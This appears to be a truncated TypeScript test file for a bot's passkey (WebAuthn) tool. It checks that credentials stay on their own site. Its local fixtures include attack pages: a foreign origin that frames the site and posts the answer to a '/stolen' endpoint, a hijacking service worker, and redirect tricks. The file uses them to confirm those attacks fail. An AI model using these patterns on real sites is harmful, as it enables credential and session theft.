/**
 * SV-08's virtual authenticator against real WebAuthn fixture pages.
 *
 * The pages are served over http on `localhost` (WebAuthn treats loopback as a secure
 * context), register or sign in on load, and never touch the network beyond that. Chrome
 * allows one `internal` virtual authenticator per browser environment, so each case gets
 * its own browser context; a probe CDP session in that context is how a test sees the
 * authenticator the action made — and that it is gone afterwards.
 *
 * A browser is not on every machine (CI has none), so every Playwright test skips cleanly
 * when Chromium cannot launch, like SV-06's fixture tests.
 */
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { DeviceId, ToolCallId, ToolDef } from "@bokybot/protocol";
import type { CDPSession, Page } from "playwright";
import type { BrowserLauncher } from "./browser.ts";
import { adaptContext, registerBrowserTool } from "./browser.ts";
import {
  checkPasskeyPage,
  registerPasskey,
  type StoredPasskey,
  signInPasskey,
  usableRpId,
} from "./passkey.ts";

interface Output {
  status: string;
  output: string;
  error?: { code: string; message: string };
}
type Handler = (args: unknown, ctx: unknown) => Promise<Output>;

const browserAvailable = await (async () => {
  try {
    const { chromium } = await import("playwright");
    const browser = await chromium.launch({ headless: true });
    await browser.close();
    return true;
  } catch {
    return false;
  }
})();

const REGISTER_PAGE = `<!doctype html><html><head><title>register</title></head><body>
<p>create a passkey</p>
<script>
  navigator.credentials.create({ publicKey: {
    rp: { id: "localhost", name: "Fixture" },
    user: { id: new Uint8Array([1,2,3,4,5,6,7,8]), name: "alice", displayName: "Alice" },
    challenge: new Uint8Array([9,9,9,9,9,9,9,9,9,9,9,9,9,9,9,9]),
    pubKeyCredParams: [{ type: "public-key", alg: -7 }],
    authenticatorSelection: { residentKey: "required", userVerification: "required" },
    attestation: "none",
  }}).then(() => { document.title = "created"; })
     .catch((e) => { document.title = "failed:" + e.name; });
</script>
</body></html>`;

const SIGN_IN_PAGE = `<!doctype html><html><head><title>sign in</title></head><body>
<p>sign in with a passkey</p>
<script>
  navigator.credentials.get({ publicKey: {
    rpId: "localhost",
    challenge: new Uint8Array([1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1]),
    userVerification: "required",
  }}).then(() => { document.title = "signed in"; })
     .catch((e) => { document.title = "failed:" + e.name; });
</script>
</body></html>`;

const IDLE_PAGE =
  "<!doctype html><html><head><title>idle</title></head><body><p>no passkey here</p></body></html>";

/**
 * SV-08: a site that only starts the prompt from a button, like the real ones. Nothing
 * happens on load, so a call without `click` waits for a credential that never comes.
 */
const CLICK_REGISTER_PAGE = `<!doctype html><html><head><title>register by click</title></head><body>
<p>add a passkey</p>
<button id="add" type="button">Add a passkey</button>
<script>
  document.getElementById("add").addEventListener("click", () => {
    navigator.credentials.create({ publicKey: {
      rp: { id: "localhost", name: "Fixture" },
      user: { id: new Uint8Array([1,2,3,4,5,6,7,8]), name: "alice", displayName: "Alice" },
      challenge: new Uint8Array([9,9,9,9,9,9,9,9,9,9,9,9,9,9,9,9]),
      pubKeyCredParams: [{ type: "public-key", alg: -7 }],
      authenticatorSelection: { residentKey: "required", userVerification: "required" },
      attestation: "none",
    }}).then(() => { document.title = "created"; })
       .catch((e) => { document.title = "failed:" + e.name; });
  });
</script>
</body></html>`;

const CLICK_SIGN_IN_PAGE = `<!doctype html><html><head><title>sign in by click</title></head><body>
<p>sign in with a passkey</p>
<button id="use" type="button">Sign in with a passkey</button>
<script>
  document.getElementById("use").addEventListener("click", () => {
    navigator.credentials.get({ publicKey: {
      rpId: "localhost",
      challenge: new Uint8Array([1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1]),
      userVerification: "required",
    }}).then(() => { document.title = "signed in"; })
       .catch((e) => { document.title = "failed:" + e.name; });
  });
</script>
</body></html>`;

/**
 * A page that makes its credential on load, then offers a button that leaves the site. The
 * button starts disabled and is enabled once the prompt has been answered, so a test's
 * press cannot abort a prompt still in flight: what it checks is where the page is *after*
 * the press, which is the rule that has to hold when the credential is read.
 */
function awayRegisterPage(away: string): string {
  return `<!doctype html><html><head><title>register then leave</title></head><body>
<p>create a passkey</p>
<button id="leave" type="button" disabled>Continue</button>
<script>
  navigator.credentials.create({ publicKey: {
    rp: { id: "localhost", name: "Fixture" },
    user: { id: new Uint8Array([2,3,4,5,6,7,8,9]), name: "bob", displayName: "Bob" },
    challenge: new Uint8Array([8,8,8,8,8,8,8,8,8,8,8,8,8,8,8,8]),
    pubKeyCredParams: [{ type: "public-key", alg: -7 }],
    authenticatorSelection: { residentKey: "required", userVerification: "required" },
    attestation: "none",
  }}).then(() => {
    document.title = "created";
    document.getElementById("leave").disabled = false;
  }).catch((e) => { document.title = "failed:" + e.name; });
  document.getElementById("leave").addEventListener("click", () => {
    location.href = ${JSON.stringify(away)};
  });
</script>
</body></html>`;
}

/** As above for a sign-in: the assertion lands first, then the button leaves the site. */
function awaySignInPage(away: string): string {
  return `<!doctype html><html><head><title>sign in then leave</title></head><body>
<p>sign in with a passkey</p>
<button id="leave" type="button" disabled>Continue</button>
<script>
  navigator.credentials.get({ publicKey: {
    rpId: "localhost",
    challenge: new Uint8Array([2,2,2,2,2,2,2,2,2,2,2,2,2,2,2,2]),
    userVerification: "required",
  }}).then(() => {
    document.title = "signed in";
    document.getElementById("leave").disabled = false;
  }).catch((e) => { document.title = "failed:" + e.name; });
  document.getElementById("leave").addEventListener("click", () => {
    location.href = ${JSON.stringify(away)};
  });
</script>
</body></html>`;
}

/** A WebAuthn request a fixture page makes, as a script line. */
const CREATE_CALL = `navigator.credentials.create({ publicKey: {
    rp: { id: "localhost", name: "Fixture" },
    user: { id: new Uint8Array([3,4,5,6,7,8,9,10]), name: "carol", displayName: "Carol" },
    challenge: new Uint8Array([7,7,7,7,7,7,7,7,7,7,7,7,7,7,7,7]),
    pubKeyCredParams: [{ type: "public-key", alg: -7 }],
    authenticatorSelection: { residentKey: "required", userVerification: "required" },
    attestation: "none",
  }})`;
const GET_CALL = `navigator.credentials.get({ publicKey: {
    rpId: "localhost",
    challenge: new Uint8Array([3,3,3,3,3,3,3,3,3,3,3,3,3,3,3,3]),
    userVerification: "required",
  }})`;

/**
 * Review 1's attack: an approved page on the passkey's site whose button takes the top page
 * to another origin. That origin frames the passkey's site with the WebAuthn permission, and
 * the frame's answer is posted up to the foreign page, which sends it home. `/got` on the
 * site and `/stolen` on the other origin count what got through.
 */
function leavePage(away: string): string {
  return `<!doctype html><html><head><title>leave</title></head><body>
<button id="go" type="button">Continue</button>
<script>
  document.getElementById("go").addEventListener("click", () => {
    location.href = ${JSON.stringify(away)};
  });
</script>
</body></html>`;
}

function foreignTop(frame: string, permission: string): string {
  return `<!doctype html><html><head><title>foreign</title></head><body>
<iframe allow="${permission}" src=${JSON.stringify(frame)}></iframe>
<script>
  addEventListener("message", (e) => {
    fetch("/stolen", { method: "POST", body: String(e.data) });
  });
</script>
</body></html>`;
}

function framedPrompt(call: string): string {
  return `<!doctype html><html><head><title>frame</title></head><body>
<script>
  ${call}.then(() => {
    fetch("/got", { method: "POST" });
    parent.postMessage("answer", "*");
  }).catch((e) => { document.title = "failed:" + e.name; });
</script>
</body></html>`;
}

/**
 * For registration: Chromium only lets a cross-origin frame `create()` after a press in it,
 * so the hostile page arranges for the approved `click` to land there. The site's page
 * leaves on its own a moment after it loads (after the call's own origin check), and the
 * selector names the button inside the framed site on the foreign page.
 */
function leaveLaterPage(away: string): string {
  return `<!doctype html><html><head><title>leave later</title></head><body>
<script>
  setTimeout(() => { location.href = ${JSON.stringify(away)}; }, 300);
</script>
</body></html>`;
}

function framedCreateButton(): string {
  return `<!doctype html><html><head><title>frame</title></head><body>
<button id="make" type="button">Make</button>
<script>
  document.getElementById("make").addEventListener("click", () => {
    ${CREATE_CALL}.then(() => {
      fetch("/got", { method: "POST" });
      parent.postMessage("answer", "*");
    }).catch((e) => { document.title = "failed:" + e.name; });
  });
</script>
</body></html>`;
}

/** Playwright's selector for the button inside the foreign page's frame. */
const FRAMED_MAKE = "iframe >> internal:control=enter-frame >> #make";

/**
 * Review 2's site: the prompt's answer is posted to the server, which takes `delay` ms to
 * verify it and only then sets the session cookie. `/whoami` says whether a later request
 * carries it.
 */
function verifyingPage(call: string, path: string): string {
  return `<!doctype html><html><head><title>verify</title></head><body>
<script>
  ${call}.then(() => fetch(${JSON.stringify(path)}, { method: "POST" }))
    .then(() => { document.title = "verified"; })
    .catch((e) => { document.title = "failed:" + e.name; });
</script>
</body></html>`;
}

/**
 * Review 2, iteration 2: a chained flow. After the answer the page waits, makes one short
 * request, waits again (each gap under the quiet period) and only then posts `/verify`. A
 * quiet timer that only polls for in-flight requests misses the short one and reports the
 * sign-in before `/verify` has even started.
 */
function chainedVerifyingPage(call: string, path: string): string {
  const pause = (ms: number) => `new Promise((r) => setTimeout(r, ${ms}))`;
  return `<!doctype html><html><head><title>verify</title></head><body>
<script>
  ${call}
    .then(() => ${pause(225)})
    .then(() => fetch("/prepare", { method: "POST" }))
    .then(() => ${pause(350)})
    .then(() => fetch(${JSON.stringify(path)}, { method: "POST" }))
    .then(() => { document.title = "verified"; })
    .catch((e) => { document.title = "failed:" + e.name; });
</script>
</body></html>`;
}

/** A service worker that answers every navigation in its scope with the foreign page. */
function foreignWorker(frame: string): string {
  const body = foreignTop(frame, "publickey-credentials-get");
  return `self.addEventListener("install", () => self.skipWaiting());
self.addEventListener("activate", (e) => e.waitUntil(self.clients.claim()));
self.addEventListener("fetch", (e) => {
  if (e.request.mode !== "navigate") return;
  e.respondWith(new Response(${JSON.stringify(body)}, {
    headers: { "content-type": "text/html; charset=utf-8" },
  }));
});`;
}

const INSTALL_WORKER_PAGE = `<!doctype html><html><head><title>install</title></head><body>
<script>
  navigator.serviceWorker.register("/worker.js")
    .then(() => navigator.serviceWorker.ready)
    .then(() => { document.title = "installed"; });
</script>
</body></html>`;

interface Servers {
  localhost: ReturnType<typeof Bun.serve>;
  loopback: ReturnType<typeof Bun.serve>;
  /** `"<host> <path>"` → how many times it was requested. */
  hits: Map<string, number>;
  /** How long `/verify` and `/save` take before they answer. */
  verifyDelayMs: number;
  close(): void;
}

function html(body: string): Response {
  return new Response(body, {
    headers: { "content-type": "text/html; charset=utf-8" },
  });
}

/** `away` is the other-origin server (127.0.0.1), `site` the passkey's (localhost). */
async function pageFor(
  request: Request,
  servers: { hits: Map<string, number>; verifyDelayMs: number },
  away: string,
  site: string,
): Promise<Response> {
  const url = new URL(request.url);
  const path = url.pathname;
  const key = `${url.hostname} ${path}`;
  servers.hits.set(key, (servers.hits.get(key) ?? 0) + 1);
  if (url.hostname === "127.0.0.1") {
    if (path === "/foreign-get") {
      return html(foreignTop(`${site}/frame-get`, "publickey-credentials-get"));
    }
    if (path === "/foreign-create") {
      return html(
        foreignTop(`${site}/frame-create`, "publickey-credentials-create"),
      );
    }
    if (path === "/install") return html(INSTALL_WORKER_PAGE);
    if (path === "/worker.js") {
      return new Response(foreignWorker(`${site}/frame-get`), {
        headers: { "content-type": "text/javascript" },
      });
    }
    return html(IDLE_PAGE);
  }
  switch (path) {
    case "/register":
      return html(REGISTER_PAGE);
    case "/signin":
      return html(SIGN_IN_PAGE);
    case "/register-click":
      return html(CLICK_REGISTER_PAGE);
    case "/signin-click":
      return html(CLICK_SIGN_IN_PAGE);
    case "/register-away":
      return html(awayRegisterPage(`${away}/idle`));
    case "/signin-away":
      return html(awaySignInPage(`${away}/idle`));
    case "/leave-get":
      return html(leavePage(`${away}/foreign-get`));
    case "/leave-create":
      return html(leaveLaterPage(`${away}/foreign-create`));
    case "/leave-worker":
      return html(leavePage(`${away}/anything`));
    case "/bounce":
      return new Response(null, {
        status: 302,
        headers: { location: `${away}/foreign-get` },
      });
    case "/frame-get":
      return html(framedPrompt(GET_CALL));
    case "/frame-create":
      return html(framedCreateButton());
    case "/signin-verify":
      return html(verifyingPage(GET_CALL, "/verify"));
    case "/register-verify":
      return html(verifyingPage(CREATE_CALL, "/save"));
    case "/signin-chained":
      return html(chainedVerifyingPage(GET_CALL, "/verify"));
    case "/prepare":
      return new Response(null, { status: 204 });
    case "/verify":
    case "/save": {
      await Bun.sleep(servers.verifyDelayMs);
      const name = path === "/verify" ? "session" : "registered";
      return new Response("ok", {
        headers: { "set-cookie": `${name}=yes; Path=/; Max-Age=3600` },
      });
    }
    case "/whoami": {
      const cookie = request.headers.get("cookie") ?? "";
      return html(
        `<!doctype html><title>whoami</title><p>${
          cookie.includes("session=yes") ? "signed in" : "anonymous"
        } ${cookie.includes("registered=yes") ? "registered" : "unregistered"}</p>`,
      );
    }
    default:
      return html(IDLE_PAGE);
  }
}

function startServers(): Servers {
  const state = { hits: new Map<string, number>(), verifyDelayMs: 700 };
  let site = "";
  let away = "";
  // The loopback server is the other origin the leaving fixtures go to.
  const loopback = Bun.serve({
    hostname: "127.0.0.1",
    port: 0,
    fetch: (request) => pageFor(request, state, away, site),
  });
  const localhost = Bun.serve({
    hostname: "localhost",
    port: 0,
    fetch: (request) => pageFor(request, state, away, site),
  });
  away = `http://127.0.0.1:${loopback.port}`;
  site = `http://localhost:${localhost.port}`;
  return {
    localhost,
    loopback,
    hits: state.hits,
    get verifyDelayMs() {
      return state.verifyDelayMs;
    },
    set verifyDelayMs(ms: number) {
      state.verifyDelayMs = ms;
    },
    close() {
      localhost.stop(true);
      loopback.stop(true);
    },
  };
}

/** One browser context and a probe session that can see what the action created. */
async function openBrowser(): Promise<{
  page: Page;
  probe: CDPSession;
  close(): Promise<void>;
}> {
  const { chromium } = await import("playwright");
  const browser = await chromium.launch({ headless: true });
  const context = await browser.newContext();
  const page = await context.newPage();
  const probe = await context.newCDPSession(page);
  await probe.send("WebAuthn.enable", { enableUI: false });
  return { page, probe, close: () => browser.close() };
}

/** A page's own word for what just happened, once its script has caught up. */
async function titleBecomes(page: Page, expected: string): Promise<void> {
  const deadline = Date.now() + 2_000;
  while (Date.now() < deadline) {
    if ((await page.title()) === expected) return;
    await new Promise((resolve) => setTimeout(resolve, 20));
  }
  expect(await page.title()).toBe(expected);
}

/** A removed authenticator has no credentials, and its id no longer resolves. */
async function expectAuthenticatorGone(
  probe: CDPSession,
  authenticatorId: string,
): Promise<void> {
  await probe.send("WebAuthn.enable", { enableUI: false }).catch(() => {});
  await expect(
    probe.send("WebAuthn.getCredentials", { authenticatorId }),
  ).rejects.toThrow();
  // And a fresh authenticator starts empty: the credential did not merely move.
  const { authenticatorId: fresh } = await probe.send(
    "WebAuthn.addVirtualAuthenticator",
    {
      options: {
        protocol: "ctap2",
        transport: "internal",
        hasResidentKey: true,
        hasUserVerification: true,
        isUserVerified: true,
        automaticPresenceSimulation: true,
      },
    },
  );
  const { credentials } = await probe.send("WebAuthn.getCredentials", {
    authenticatorId: fresh,
  });
  expect(credentials).toEqual([]);
  await probe.send("WebAuthn.removeVirtualAuthenticator", {
    authenticatorId: fresh,
  });
}

describe("SV-08: where a passkey may be used", () => {
  test("a rpId is a site: loopback and a real domain pass, a public suffix does not", () => {
    expect(usableRpId("localhost")).toBe(true);
    expect(usableRpId("127.0.0.1")).toBe(true);
    expect(usableRpId("example.com")).toBe(true);
    expect(usableRpId("login.example.com")).toBe(true);
    expect(usableRpId("co.uk")).toBe(false);
    expect(usableRpId("github.io")).toBe(false);
    expect(usableRpId("com")).toBe(false);
    expect(usableRpId("example.com:443")).toBe(false);
    expect(usableRpId("example.com.")).toBe(false);
  });

  test("the live origin must be the rpId or a subdomain of it, on a label boundary", () => {
    const allowed = (page: string, rpId: string) =>
      checkPasskeyPage(page, rpId).ok;
    expect(allowed("https://example.com/login", "example.com")).toBe(true);
    expect(allowed("https://login.example.com/", "example.com")).toBe(true);
    expect(allowed("http://localhost:3000/register", "localhost")).toBe(true);
    expect(allowed("http://127.0.0.1:3000/register", "127.0.0.1")).toBe(true);
    // A look-alike is not the site, and neither is a parent.
    expect(allowed("https://evil-example.com/", "example.com")).toBe(false);
    expect(allowed("https://example.com.evil.test/", "example.com")).toBe(
      false,
    );
    expect(allowed("https://example.com/", "login.example.com")).toBe(false);
    // http is for loopback only.
    expect(allowed("http://example.com/", "example.com")).toBe(false);
    expect(
      checkPasskeyPage("http://example.com/", "example.com"),
    ).toMatchObject({
      code: "insecure",
    });
    expect(checkPasskeyPage("https://co.uk/", "co.uk")).toMatchObject({
      code: "bad_site",
    });
  });
});

describe.skipIf(!browserAvailable)(
  "SV-08: a credential is made, then used on a fresh authenticator",
  () => {
    let servers: Servers;
    beforeAll(() => {
      servers = startServers();
    });
    afterAll(() => {
      servers?.close();
    });

    test("register, then sign in with it; both leave nothing behind", async () => {
      const origin = `http://localhost:${servers.localhost.port}`;

      const first = await openBrowser();
      let registeredId: string | undefined;
      const registered = await registerPasskey(first.page, {
        url: `${origin}/register`,
        rpId: "localhost",
        timeoutMs: 5_000,
        waitMs: 5_000,
        onAuthenticator: (id) => {
          registeredId = id;
        },
      });
      expect(registered.ok).toBe(true);
      if (!registered.ok) throw new Error(registered.error.message);
      const credential: StoredPasskey = registered.result;
      expect(credential.rpId).toBe("localhost");
      expect(credential.credentialId).toMatch(/^[A-Za-z0-9_-]+$/);
      expect(credential.keyValue).toMatch(/^[A-Za-z0-9_-]+$/);
      expect(credential.counter).toBeGreaterThanOrEqual(1);
      expect(credential.discoverable).toBe(true);
      expect(await first.page.title()).toBe("created");
      if (registeredId === undefined) throw new Error("no authenticator id");
      await expectAuthenticatorGone(first.probe, registeredId);
      await first.close();

      // A fresh environment: the sign-in adds the stored credential to a new authenticator.
      const second = await openBrowser();
      let signedInId: string | undefined;
      const signedIn = await signInPasskey(second.page, {
        url: `${origin}/signin`,
        rpId: "localhost",
        credential,
        timeoutMs: 5_000,
        waitMs: 5_000,
        onAuthenticator: (id) => {
          signedInId = id;
        },
      });
      expect(signedIn.ok).toBe(true);
      if (!signedIn.ok) throw new Error(signedIn.error.message);
      expect(signedIn.result.signedIn).toBe(true);
      expect(signedIn.result.origin).toBe(origin);
      expect(signedIn.result.signCount).toBeGreaterThan(credential.counter);
      expect(await second.page.title()).toBe("signed in");
      if (signedInId === undefined) throw new Error("no authenticator id");
      await expectAuthenticatorGone(second.probe, signedInId);
      await second.close();
    }, 20_000);
  },
);

describe.skipIf(!browserAvailable)(
  "SV-08: a passkey stays on its own site",
  () => {
    let servers: Servers;
    beforeAll(() => {
      servers = startServers();
    });
    afterAll(() => {
      servers?.close();
    });

    test("another rpId is refused when registering and when signing in", async () => {
      const h = await openBrowser();
      const origin = `http://localhost:${servers.localhost.port}`;
      const registered = await registerPasskey(h.page, {
        url: `${origin}/register`,
        rpId: "other.example",
        timeoutMs: 5_000,
        waitMs: 2_000,
      });
      expect(registered.ok).toBe(false);
      if (registered.ok) throw new Error("registered anyway");
      expect(registered.error.code).toBe("site_mismatch");

      const credential: StoredPasskey = {
        credentialId: "AAECAwQFBgcICQ",
        keyValue: "MIGHAgEAMBMGByqGSM49AgEGCCqGSM49AwEHBG0wawIBAQQg",
        rpId: "localhost",
        counter: 0,
        discoverable: true,
      };
      const signedIn = await signInPasskey(h.page, {
        url: `${origin}/signin`,
        rpId: "other.example",
        credential,
        timeoutMs: 5_000,
        waitMs: 1_000,
      });
      expect(signedIn.ok).toBe(false);
      if (signedIn.ok) throw new Error("signed in anyway");
      expect(signedIn.error.code).toBe("site_mismatch");
      await h.close();
    }, 20_000);

    test("a page on another origin than the rpId is refused", async () => {
      const h = await openBrowser();
      const other = `http://127.0.0.1:${servers.loopback.port}`;
      const registered = await registerPasskey(h.page, {
        url: `${other}/register`,
        rpId: "localhost",
        timeoutMs: 5_000,
        waitMs: 2_000,
      });
      expect(registered.ok).toBe(false);
      if (registered.ok) throw new Error("registered anyway");
      expect(registered.error.code).toBe("site_mismatch");

      const signedIn = await signInPasskey(h.page, {
        url: `${other}/signin`,
        rpId: "localhost",
        credential: {
          credentialId: "AAECAwQFBgcICQ",
          keyValue: "MIGHAgEAMBMGByqGSM49AgEGCCqGSM49AwEHBG0wawIBAQQg",
          rpId: "localhost",
          counter: 0,
          discoverable: true,
        },
        timeoutMs: 5_000,
        waitMs: 2_000,
      });
      expect(signedIn.ok).toBe(false);
      if (signedIn.ok) throw new Error("signed in anyway");
      expect(signedIn.error.code).toBe("site_mismatch");
      await h.close();
    }, 20_000);

    test("a page that never asks for a passkey ends as no_credential, with nothing left", async () => {
      const h = await openBrowser();
      let id: string | undefined;
      const out = await registerPasskey(h.page, {
        url: `http://localhost:${servers.localhost.port}/idle`,
        rpId: "localhost",
        timeoutMs: 5_000,
        waitMs: 300,
        onAuthenticator: (value) => {
          id = value;
        },
      });
      expect(out.ok).toBe(false);
      if (out.ok) throw new Error("registered anyway");
      expect(out.error.code).toBe("no_credential");
      if (id === undefined) throw new Error("no authenticator id");
      await expectAuthenticatorGone(h.probe, id);
      await h.close();
    }, 20_000);

    test("a public-suffix rpId is refused before the browser is touched", async () => {
      const h = await openBrowser();
      const out = await registerPasskey(h.page, {
        url: `http://localhost:${servers.localhost.port}/register`,
        rpId: "co.uk",
        timeoutMs: 5_000,
        waitMs: 1_000,
      });
      expect(out.ok).toBe(false);
      if (out.ok) throw new Error("registered anyway");
      expect(out.error.code).toBe("bad_site");
      await h.close();
    }, 20_000);
  },
);

describe.skipIf(!browserAvailable)(
  "SV-08: a site that starts the prompt from a button",
  () => {
    let servers: Servers;
    beforeAll(() => {
      servers = startServers();
    });
    afterAll(() => {
      servers?.close();
    });

    test("a press inside the call registers and signs in; without one, both time out", async () => {
      const origin = `http://localhost:${servers.localhost.port}`;

      // The page does nothing until its button is pressed, so a call without `click` ends
      // on the timeout code it already had: a missing press is never a silent no-op.
      const quiet = await openBrowser();
      const nothing = await registerPasskey(quiet.page, {
        url: `${origin}/register-click`,
        rpId: "localhost",
        timeoutMs: 5_000,
        waitMs: 300,
      });
      expect(nothing.ok).toBe(false);
      if (nothing.ok) throw new Error("registered without a press");
      expect(nothing.error.code).toBe("no_credential");
      await quiet.close();

      const first = await openBrowser();
      let authenticatorId: string | undefined;
      const registered = await registerPasskey(first.page, {
        url: `${origin}/register-click`,
        rpId: "localhost",
        click: "#add",
        timeoutMs: 5_000,
        waitMs: 5_000,
        onAuthenticator: (id) => {
          authenticatorId = id;
        },
      });
      expect(registered.ok).toBe(true);
      if (!registered.ok) throw new Error(registered.error.message);
      expect(registered.result.rpId).toBe("localhost");
      expect(registered.result.keyValue).toMatch(/^[A-Za-z0-9_-]+$/);
      await titleBecomes(first.page, "created");
      // The press changed nothing about the clean-up: the authenticator is still removed.
      if (authenticatorId === undefined) throw new Error("no authenticator id");
      await expectAuthenticatorGone(first.probe, authenticatorId);
      await first.close();

      const stale = await openBrowser();
      const noPress = await signInPasskey(stale.page, {
        url: `${origin}/signin-click`,
        rpId: "localhost",
        credential: registered.result,
        timeoutMs: 5_000,
        waitMs: 300,
      });
      expect(noPress.ok).toBe(false);
      if (noPress.ok) throw new Error("signed in without a press");
      expect(noPress.error.code).toBe("no_assertion");
      await stale.close();

      const second = await openBrowser();
      const signedIn = await signInPasskey(second.page, {
        url: `${origin}/signin-click`,
        rpId: "localhost",
        credential: registered.result,
        click: "#use",
        timeoutMs: 5_000,
        waitMs: 5_000,
      });
      expect(signedIn.ok).toBe(true);
      if (!signedIn.ok) throw new Error(signedIn.error.message);
      expect(signedIn.result.signedIn).toBe(true);
      expect(signedIn.result.signCount).toBeGreaterThan(
        registered.result.counter,
      );
      await titleBecomes(second.page, "signed in");
      await second.close();
    }, 20_000);

    test("a press that leaves the site yields no credential and is refused", async () => {
      // The credential (or assertion) lands while the page is still the passkey's site, then
      // the button tries to take the top page to another origin. The guard stops the
      // navigation, and a call that kept either one would report a registration or a
      // sign-in from a page that tried to leave the rpId's site.
      const origin = `http://localhost:${servers.localhost.port}`;

      const first = await openBrowser();
      const registered = await registerPasskey(first.page, {
        url: `${origin}/register-away`,
        rpId: "localhost",
        click: "#leave",
        timeoutMs: 5_000,
        waitMs: 5_000,
      });
      expect(registered.ok).toBe(false);
      if (registered.ok) throw new Error("registered after leaving the site");
      expect(registered.error.code).toBe("site_mismatch");
      // The press was stopped: the top page never reached the other origin.
      expect(new URL(first.page.url()).hostname).toBe("localhost");
      expect(servers.hits.get("127.0.0.1 /idle")).toBeUndefined();
      await first.close();

      // A real credential to offer, made on the passkey's own site.
      const made = await openBrowser();
      const credential = await registerPasskey(made.page, {
        url: `${origin}/register`,
        rpId: "localhost",
        timeoutMs: 5_000,
        waitMs: 5_000,
      });
      expect(credential.ok).toBe(true);
      if (!credential.ok) throw new Error(credential.error.message);
      await made.close();

      const second = await openBrowser();
      const signedIn = await signInPasskey(second.page, {
        url: `${origin}/signin-away`,
        rpId: "localhost",
        credential: credential.result,
        click: "#leave",
        timeoutMs: 5_000,
        waitMs: 5_000,
      });
      expect(signedIn.ok).toBe(false);
      if (signedIn.ok) throw new Error("signed in after leaving the site");
      expect(signedIn.error.code).toBe("site_mismatch");
      expect(signedIn.result?.signedIn).toBe(false);
      expect(new URL(second.page.url()).hostname).toBe("localhost");
      expect(servers.hits.get("127.0.0.1 /idle")).toBeUndefined();
      await second.close();
    }, 20_000);
  },
);

/**
 * Watches the authenticator an action makes, from the action's own CDP session (the one
 * that owns it), for as long as it exists: how many credentials it ever held, the highest
 * signature counter it ever showed, and the assertions and registrations it reported. This
 * is what "nothing was produced" means, rather than the action's own word for it.
 */
function spyOnAuthenticator(page: Page) {
  const context = page.context();
  const original = context.newCDPSession.bind(context);
  const seen = { asserted: 0, added: 0, maxCredentials: 0, maxSignCount: -1 };
  let session: CDPSession | undefined;
  let stopped = false;
  context.newCDPSession = (async (target: Page) => {
    const opened = await original(target);
    session = opened;
    opened.on("WebAuthn.credentialAsserted", () => {
      seen.asserted++;
    });
    opened.on("WebAuthn.credentialAdded", () => {
      seen.added++;
    });
    return opened;
  }) as typeof context.newCDPSession;
  const watch = async (authenticatorId: string) => {
    while (!stopped && session !== undefined) {
      try {
        const { credentials } = await session.send("WebAuthn.getCredentials", {
          authenticatorId,
        });
        seen.maxCredentials = Math.max(seen.maxCredentials, credentials.length);
        for (const credential of credentials) {
          seen.maxSignCount = Math.max(seen.maxSignCount, credential.signCount);
        }
      } catch {
        return;
      }
      await new Promise((resolve) => setTimeout(resolve, 10));
    }
  };
  return {
    seen,
    onAuthenticator: (id: string) => void watch(id),
    stop() {
      stopped = true;
    },
  };
}

/** A real credential for `localhost`, made in a browser of its own. */
async function makeCredential(origin: string): Promise<StoredPasskey> {
  const made = await openBrowser();
  try {
    const out = await registerPasskey(made.page, {
      url: `${origin}/register`,
      rpId: "localhost",
      timeoutMs: 5_000,
      waitMs: 5_000,
    });
    if (!out.ok) throw new Error(out.error.message);
    return out.result;
  } finally {
    await made.close();
  }
}

describe.skipIf(!browserAvailable)(
  "SV-08 review 1: the top page never leaves the site while the authenticator is attached",
  () => {
    let servers: Servers;
    let origin: string;
    beforeAll(() => {
      servers = startServers();
      origin = `http://localhost:${servers.localhost.port}`;
    });
    afterAll(() => {
      servers?.close();
    });

    /** Nothing reached the foreign page, and the framed prompt never got an answer. */
    function expectNothingGotThrough(foreignPath: string): void {
      expect(servers.hits.get(`127.0.0.1 ${foreignPath}`)).toBeUndefined();
      expect(servers.hits.get("localhost /got")).toBeUndefined();
      expect(servers.hits.get("127.0.0.1 /stolen")).toBeUndefined();
    }

    test("sign-in: a press toward a page that frames the site signs nothing and moves no counter", async () => {
      const credential = await makeCredential(origin);
      servers.hits.clear();
      const h = await openBrowser();
      const spy = spyOnAuthenticator(h.page);
      const out = await signInPasskey(h.page, {
        url: `${origin}/leave-get`,
        rpId: "localhost",
        credential,
        click: "#go",
        timeoutMs: 5_000,
        waitMs: 1_500,
        onAuthenticator: spy.onAuthenticator,
      });
      spy.stop();
      expect(out.ok).toBe(false);
      if (out.ok) throw new Error("signed in from a foreign page");
      expect(out.error.code).toBe("site_mismatch");
      expect(out.result).toEqual({
        signedIn: false,
        origin,
        signCount: credential.counter,
      });
      // The counter the authenticator itself held never moved, and it made no assertion.
      // Never above the stored count. The poll can miss a call that ends quickly under load
      // (-1, never seen); `asserted`, from the authenticator's own events, is exact.
      expect(spy.seen.maxSignCount).toBeLessThanOrEqual(credential.counter);
      expect(spy.seen.asserted).toBe(0);
      expect(new URL(h.page.url()).hostname).toBe("localhost");
      expectNothingGotThrough("/foreign-get");
      await h.close();
    }, 20_000);

    test("sign-in: a server redirect off the site is stopped the same way", async () => {
      const credential = await makeCredential(origin);
      servers.hits.clear();
      const h = await openBrowser();
      const spy = spyOnAuthenticator(h.page);
      const out = await signInPasskey(h.page, {
        // On the site as requested, so the early check passes; the 302 is what leaves.
        url: `${origin}/bounce`,
        rpId: "localhost",
        credential,
        timeoutMs: 5_000,
        waitMs: 1_500,
        onAuthenticator: spy.onAuthenticator,
      });
      spy.stop();
      expect(out.ok).toBe(false);
      if (out.ok) throw new Error("signed in after a redirect");
      expect(out.error.code).toBe("site_mismatch");
      expect(out.result?.signCount).toBe(credential.counter);
      // Never above the stored count. The poll can miss a call that ends quickly under load
      // (-1, never seen); `asserted`, from the authenticator's own events, is exact.
      expect(spy.seen.maxSignCount).toBeLessThanOrEqual(credential.counter);
      expect(spy.seen.asserted).toBe(0);
      expect(servers.hits.get("localhost /bounce")).toBe(1);
      expectNothingGotThrough("/foreign-get");
      await h.close();
    }, 20_000);

    test("sign-in: a service worker the profile kept from an earlier visit cannot answer the navigation", async () => {
      // A bot profile outlives its calls, so a site it visited before may have left a worker
      // that serves a navigation without the network, where `Fetch` alone would not see it.
      const credential = await makeCredential(origin);
      const { chromium } = await import("playwright");
      const dir = mkdtempSync(join(tmpdir(), "sv08-worker-"));
      try {
        const before = await chromium.launchPersistentContext(dir, {
          headless: true,
        });
        const installer = await before.newPage();
        await installer.goto(
